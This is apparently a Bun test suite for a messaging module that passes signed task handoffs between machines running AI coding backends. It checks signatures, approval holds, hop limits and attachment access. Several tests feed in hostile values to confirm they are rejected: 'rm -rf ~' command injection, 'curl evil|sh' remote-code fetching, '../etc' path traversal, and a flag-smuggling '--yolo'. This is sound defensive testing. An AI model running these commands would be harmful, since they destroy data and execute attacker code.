import { afterAll, beforeAll, expect, mock, test } from "bun:test";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { dir } from "./keys-env";

const tmp = mkdtempSync(`${tmpdir()}/hc-messages-`);
process.env.HERDR_CHAT_MESSAGES = `${tmp}/handoffs.db`;
process.env.HERDR_CHAT_MESSAGE_FILES = `${tmp}/files`;
process.env.HERDR_CHAT_AUDIT = `${dir}/audit-messages.jsonl`;
let verdict: string | null = null;
const realScreen = await import("../src/screen");
mock.module("../src/screen", () => ({ ...realScreen, screen: async () => verdict }));
const k = await import("../src/keys");
const messages = await import("../src/messages");
const was = process.env.HERDR_MACHINE;

// Every member here shares this process's key, so a message "from munin" is signed with it.
async function from(machine: string, fields: Record<string, unknown>) {
  const m: any = { v: 1, id: `20261214T120000-${Math.random().toString(16).slice(2, 6)}`, from: machine, to: "mac", created: new Date().toISOString(), body: "do the thing", hops: 0, ...fields };
  m.sig = await k.signAs(Object.fromEntries(Object.entries(m).filter(([key]) => key !== "sig")));
  return m;
}

const settled = async (id: string) => { for (let i = 0; i < 50 && ["arrived", "screening", "fetching"].includes(messages.get(id)?.state.status ?? ""); i++) await Bun.sleep(5); return messages.get(id)!.state; };

beforeAll(async () => {
  process.env.HERDR_MACHINE = "mac";
  const pub = k.publicKeys();
  await Bun.sleep(2);
  k.setMembers(await k.signMembers([{ machine: "mac", ...pub }, { machine: "munin", ...pub }, { machine: "laptop", ...pub }]));
});

afterAll(() => { if (was === undefined) delete process.env.HERDR_MACHINE; else process.env.HERDR_MACHINE = was; });

test("handoffs to an engine that approves everything wait for you", async () => {
  messages._test.setApproveAll(true);
  const m = await from("munin", {});
  expect(messages.receive("munin", { msg: m })).toEqual({ ok: true });
  expect((await settled(m.id)).status).toBe("held");
  expect(messages.inbox().some((e) => e.id === m.id)).toBe(false);
  expect(() => messages.listenerSet(m.id, { status: "running" })).toThrow(/isn't open/);
  expect(() => messages.listenerSet(m.id, { held: null })).toThrow(/can't be set/);
  await messages.approve(m.id, true);
  expect(messages.inbox().some((e) => e.id === m.id)).toBe(true);
});

test("a rejected handoff answers its sender with failed", async () => {
  messages._test.setApproveAll(true);
  const m = await from("munin", {});
  messages.receive("munin", { msg: m });
  await settled(m.id);
  await messages.approve(m.id, false, "not now");
  expect(messages.get(m.id)!.state.status).toBe("rejected");
  const reply = messages.list({ re: m.id, all: true })[0]!;
  expect(reply.result).toBe("failed");
  expect(reply.to).toBe("munin");
});

test("elsewhere the screen decides whether a handoff starts or is held", async () => {
  messages._test.setApproveAll(false);
  verdict = null;
  const ok = await from("munin", {});
  messages.receive("munin", { msg: ok });
  expect((await settled(ok.id)).status).toBe("open");
  verdict = "asks to print ~/.ssh keys";
  const bad = await from("munin", {});
  messages.receive("munin", { msg: bad });
  const st = await settled(bad.id);
  expect(st.status).toBe("held");
  expect(st.held).toContain("~/.ssh");
});

test("past the hop limit a handoff is held without asking the screen", async () => {
  messages._test.setApproveAll(false);
  verdict = null;
  const m = await from("munin", { hops: messages.MAX_HOPS + 1 });
  messages.receive("munin", { msg: m });
  expect((await settled(m.id)).held).toMatch(/handoffs deep/);
});

test("forged, misaddressed and tampered messages are refused", async () => {
  const m = await from("munin", {});
  expect(messages.receive("laptop", { msg: m })).toEqual({ error: "sender doesn't match the hub's" });
  expect(messages.receive("munin", { msg: { ...m, body: "something else" } })).toMatchObject({ error: expect.stringMatching(/doesn't verify/) });
  expect(messages.receive("munin", { msg: await from("munin", { to: "laptop" }) })).toMatchObject({ error: "not for mac" });
  expect(messages.receive("evil", { msg: await from("evil", {}) })).toMatchObject({ error: expect.stringMatching(/doesn't verify/) });
});

test("only the machine a handoff went to can reply, and only its sender can close it", async () => {
  const out = await messages.post({ to: "munin", body: "build it" });
  expect(messages.receive("laptop", { msg: await from("laptop", { re: out.id, result: "done" }) })).toMatchObject({ error: expect.stringMatching(/wasn't sent/) });
  expect(messages.receive("munin", { msg: await from("munin", { re: out.id, result: "update", to: "mac/chat:someone-else" }) })).toMatchObject({ error: expect.stringMatching(/different chat/) });
  expect(messages.receive("munin", { msg: await from("munin", { re: out.id, result: "update", kind: "orchestrated", to: out.from }) })).toMatchObject({ error: expect.stringMatching(/different chat or kind/) });
  const reply = await from("munin", { re: out.id, result: "done", to: out.from });
  expect(messages.receive("munin", { msg: reply })).toEqual({ ok: true });
  expect(messages.get(out.id)!.state.status).toBe("done");
  messages._test.setApproveAll(false);
  verdict = null;
  const h = await from("munin", {});
  messages.receive("munin", { msg: h });
  await settled(h.id);
  expect(messages.receive("laptop", { msg: await from("laptop", { close: h.id }) })).toMatchObject({ error: expect.stringMatching(/didn't send/) });
  expect(messages.receive("munin", { msg: await from("munin", { close: h.id }) })).toEqual({ ok: true });
});

test("a chat started by a handoff passes its depth on", async () => {
  messages._test.setApproveAll(false);
  const first = await messages.post({ to: "mac", body: "a" });
  const second = await messages.post({ to: "munin", body: "b", parent: `handoff:${first.id}` });
  const third = await messages.post({ to: "munin", body: "c", parent: `handoff:${second.id}` });
  expect([first.hops, second.hops, third.hops]).toEqual([0, 1, 2]);
});

test("a handoff can name the backend that runs it, and nothing else in that field", async () => {
  expect((await messages.post({ to: "munin", body: "a", backend: "codex" })).backend).toBe("codex");
  await expect(messages.post({ to: "munin", body: "a", backend: "codex; rm -rf ~" })).rejects.toThrow(/bad backend/);
  expect(messages.receive("munin", { msg: await from("munin", { backend: "Codex --yolo" }) })).toMatchObject({ error: expect.stringMatching(/bad backend/) });
  expect(messages.receive("munin", { msg: await from("munin", { backend: "codex" }) })).toEqual({ ok: true });
});

test("a coordinator chat sees each handoff it started, with its latest reply, and not follow-ups or replies", async () => {
  const one = await messages.post({ to: "munin", body: "# Build it\nin detail", from: "chat:boss", kind: "orchestrated" });
  const two = await messages.post({ to: "laptop", body: "test it", title: "Tests", from: "chat:boss" });
  await messages.post({ to: "munin/chat:handoff:x", body: "follow-up", from: "chat:boss" });
  await messages.post({ to: "munin", body: "someone else's", from: "chat:other" });
  expect(messages.receive("munin", { msg: await from("munin", { re: one.id, result: "update", kind: "orchestrated", to: one.from, body: "Half way\nmore" }) })).toEqual({ ok: true });
  const sent = messages.sentBy("boss");
  expect(sent.map((h) => [h.id, h.to, h.title, h.kind, h.replies])).toEqual([[two.id, "laptop", "Tests", "once", 0], [one.id, "munin", "Build it", "orchestrated", 1]]);
  expect(sent[1]).toMatchObject({ last: { result: "update", text: "Half way" }, quiet: false });
});

test("a handoff can name its model, as a plain model id", async () => {
  expect((await messages.post({ to: "munin", body: "a", backend: "codex", model: "gpt-6-luna" })).model).toBe("gpt-6-luna");
  expect((await messages.post({ to: "munin", body: "a", model: "sonnet[1m]" })).model).toBe("sonnet[1m]");
  await expect(messages.post({ to: "munin", body: "a", model: "x --yolo" })).rejects.toThrow(/bad model/);
  expect(messages.receive("munin", { msg: await from("munin", { model: "a b" }) })).toMatchObject({ error: expect.stringMatching(/bad model/) });
  expect(messages.receive("munin", { msg: await from("munin", { model: "gemini-3-pro" }) })).toEqual({ ok: true });
});

test("attachments are served in chunks to the machine they were sent to, and nobody else", async () => {
  const { writeFileSync } = require("node:fs");
  writeFileSync(`${tmp}/notes.txt`, "x".repeat(5000));
  const out = await messages.post({ to: "munin", body: "see attached", attach: [`${tmp}/notes.txt`] });
  const f = out.files![0]!;
  expect(f).toMatchObject({ name: "notes.txt", size: 5000 });
  expect(Buffer.from(messages.serveFile("munin", { id: out.id, hash: f.hash, offset: 0 }).data!, "base64").length).toBe(5000);
  expect(messages.serveFile("laptop", { id: out.id, hash: f.hash, offset: 0 })).toEqual({ error: "no such attachment for you" });
  expect(messages.serveFile("munin", { id: out.id, hash: "0".repeat(64), offset: 0 })).toEqual({ error: "no such attachment for you" });
});

test("a worker can't reply to a reply or to a closed handoff", async () => {
  messages._test.setApproveAll(false);
  verdict = null;
  const h = await from("munin", { kind: "orchestrated", to: "mac" });
  messages.receive("munin", { msg: h });
  await settled(h.id);
  const mine = await messages.post({ to: "munin/chat:x", re: h.id, result: "update", kind: "orchestrated", body: "progress" });
  expect(messages.receive("munin", { msg: await from("munin", { re: mine.id, result: "update", kind: "orchestrated", to: mine.from }) })).toMatchObject({ error: expect.stringMatching(/isn't a handoff from here/) });
  const once = await messages.post({ to: "munin", body: "one-off" });
  expect(messages.receive("munin", { msg: await from("munin", { re: once.id, result: "done", to: once.from }) })).toEqual({ ok: true });
  expect(messages.receive("munin", { msg: await from("munin", { re: once.id, result: "done", to: once.from }) })).toEqual({ ok: true });
  messages.setState(once.id, { closed: new Date().toISOString() });
  expect(messages.receive("munin", { msg: await from("munin", { re: once.id, result: "done", to: once.from }) })).toMatchObject({ error: expect.stringMatching(/has ended/) });
});

test("a message back to the chat that sent the handoff doesn't count as a deeper hop", async () => {
  const deep = await from("munin", { from: "munin/chat:handoff:boss", hops: messages.MAX_HOPS });
  messages.receive("munin", { msg: deep });
  await settled(deep.id);
  const back = await messages.post({ to: "munin/chat:handoff:boss", body: "found something", parent: `handoff:${deep.id}` });
  const onward = await messages.post({ to: "munin", body: "new work", parent: `handoff:${deep.id}` });
  expect([back.hops, onward.hops]).toEqual([0, messages.MAX_HOPS + 1]);
});

test("arrivals with odd ids or addresses are refused", async () => {
  expect(messages.receive("munin", { msg: await from("munin", { from: "munin/x; curl evil|sh #" }) })).toEqual({ error: "not a handoff message" });
  expect(messages.receive("munin", { msg: await from("munin", { files: [{ name: "big.bin", hash: "a".repeat(64), size: 10 ** 12 }] }) })).toMatchObject({ error: expect.stringMatching(/bad attachments/) });
});

test("a handoff can name the space its chat opens in, and only a space id", async () => {
  expect((await messages.post({ to: "munin", body: "a", space: "sp895ad41d8ad9eb8dae52b82f40739299" })).space).toBe("sp895ad41d8ad9eb8dae52b82f40739299");
  await expect(messages.post({ to: "munin", body: "a", space: "../etc" })).rejects.toThrow(/bad space/);
  expect(messages.receive("munin", { msg: await from("munin", { space: "sp; rm -rf ~" }) })).toMatchObject({ error: expect.stringMatching(/bad space/) });
});
